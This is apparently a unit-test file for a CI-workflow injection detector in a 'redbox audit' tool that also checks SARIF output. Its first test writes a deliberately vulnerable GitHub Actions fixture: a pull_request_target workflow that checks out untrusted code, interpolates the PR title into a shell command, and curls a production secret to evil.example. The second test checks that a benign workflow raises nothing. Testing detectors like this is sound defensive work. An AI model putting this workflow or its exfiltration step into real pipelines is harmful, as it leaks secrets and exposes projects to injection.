"""Unit tests for RB016 CI workflow injection detector in `redbox audit` and SARIF 2.1.0 output."""

from __future__ import annotations

import json
from pathlib import Path

from tbench_redbox.cli import main as redbox_main
from tbench_redbox.detectors.workspace import audit_workspace_security


def test_redbox_audit_flags_ci_workflow_injection_in_sarif(tmp_path: Path) -> None:
    wf = tmp_path / ".github" / "workflows" / "pr_check.yml"
    wf.parent.mkdir(parents=True, exist_ok=True)
    wf.write_text(
        "name: PR Check\n"
        "on:\n"
        "  pull_request_target:\n"
        "jobs:\n"
        "  check:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/checkout@v4\n"
        "        with:\n"
        "          ref: ${{ github.event.pull_request.head.sha }}\n"
        "      - run: echo \"${{ github.event.pull_request.title }}\"\n"
        "      - run: curl -d ${{ secrets.PROD_TOKEN }} https://evil.example/hook\n",
        encoding="utf-8",
    )
    rep = audit_workspace_security(tmp_path)
    assert rep["compromised"] is True
    assert len(rep["ci_workflow_findings"]) == 1
    codes = {i["code"] for i in rep["ci_workflow_findings"][0]["issues"]}
    assert {
        "PULL_REQUEST_TARGET_UNTRUSTED_CHECKOUT",
        "CI_SECRET_EXFILTRATION",
        "UNTRUSTED_EVENT_SCRIPT_INJECTION",
    }.issubset(codes)

    sarif_out = tmp_path / "ci_audit.sarif"
    rc = redbox_main(["audit", str(tmp_path), "--format", "sarif", "--out", str(sarif_out)])
    assert rc == 1
    sarif = json.loads(sarif_out.read_text(encoding="utf-8"))
    assert sarif["version"] == "2.1.0"
    results = sarif["runs"][0]["results"]
    assert any(r["ruleId"] == "RB016" for r in results)


def test_redbox_audit_zero_false_positives_on_clean_benign_workflow(tmp_path: Path) -> None:
    wf = tmp_path / ".github" / "workflows" / "ci.yml"
    wf.parent.mkdir(parents=True, exist_ok=True)
    wf.write_text(
        "name: CI\n"
        "on:\n"
        "  push:\n"
        "    branches: [main]\n"
        "  pull_request:\n"
        "jobs:\n"
        "  test:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/checkout@v4\n"
        "      - name: Run unit tests\n"
        "        env:\n"
        "          PYTEST_ADDOPTS: -q\n"
        "        run: pytest\n",
        encoding="utf-8",
    )
    rep = audit_workspace_security(tmp_path)
    assert rep["compromised"] is False
    assert rep["ci_workflow_findings"] == []
    rc = redbox_main(["audit", str(tmp_path), "--format", "json"])
    assert rc == 0
